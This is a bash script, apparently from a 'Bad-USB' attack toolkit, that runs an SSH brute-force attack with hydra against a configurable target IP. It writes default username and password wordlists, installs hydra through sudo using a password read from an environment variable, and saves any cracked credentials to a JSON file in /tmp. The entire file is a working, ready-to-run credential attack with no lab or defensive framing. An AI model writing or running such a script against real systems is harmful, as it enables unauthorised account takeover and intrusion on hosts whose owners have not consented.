#!/bin/bash
# Brute force attack on target services (SSH, FTP, etc.)
# Outputs JSON for dashboard
OUT_FILE="/tmp/bruteforce_result.json"

# Dynamic TARGET_IP from environment variable
TARGET="${TARGET_IP:-127.0.0.1}"

USERLIST="/tmp/Bad-USB/wordlists/users.txt"
PASSLIST="/tmp/Bad-USB/wordlists/passwords.txt"

# Default wordlists if not exist
if [ ! -f "$USERLIST" ]; then
    cat > "$USERLIST" << 'EOF'
root
admin
kali
user
test
support
EOF
fi

if [ ! -f "$PASSLIST" ]; then
    cat > "$PASSLIST" << 'EOF'
123456
password
admin
kali
root
toor
Password123
SuperSecretPassword123
EOF
fi

echo "[*] Starting brute force on $TARGET..."

# Check if hydra is installed
if ! command -v hydra &>/dev/null; then
    echo "[*] Installing hydra..."
    echo "$KALI_PASS" | sudo -S apt-get update -qq 2>/dev/null
    echo "$KALI_PASS" | sudo -S apt-get install -y hydra 2>/dev/null
fi

# Try SSH brute force
echo "[*] SSH brute force..."
HYDRA_OUT=$(hydra -L "$USERLIST" -P "$PASSLIST" -t 4 -f ssh://"$TARGET" 2>&1)

# Parse hydra output
FOUND_USER=""
FOUND_PASS=""
if echo "$HYDRA_OUT" | grep -q "login:"; then
    FOUND_USER=$(echo "$HYDRA_OUT" | grep "login:" | awk '{print $5}')
    FOUND_PASS=$(echo "$HYDRA_OUT" | grep "login:" | awk '{print $7}')
fi

# Build JSON
python3 - "$FOUND_USER" "$FOUND_PASS" "$TARGET" "$HYDRA_OUT" << 'PYEOF'
import json, sys, datetime
user, password, target, raw = sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4]

result = {
    "script": "atk_bruteforce.sh",
    "timestamp": datetime.datetime.now().isoformat(),
    "target": target,
    "status": "success",
    "sections": {
        "bruteforce": {
            "service": "ssh",
            "target": target,
            "attempts": len(raw.splitlines()),
            "found": bool(user),
            "credentials": {"username": user, "password": password} if user else None,
            "raw_output": raw[:2000]
        }
    }
}

with open("/tmp/bruteforce_result.json", "w") as f:
    json.dump(result, f, indent=2)

print(json.dumps(result))
PYEOF

echo "[+] Brute force complete. Results in $OUT_FILE"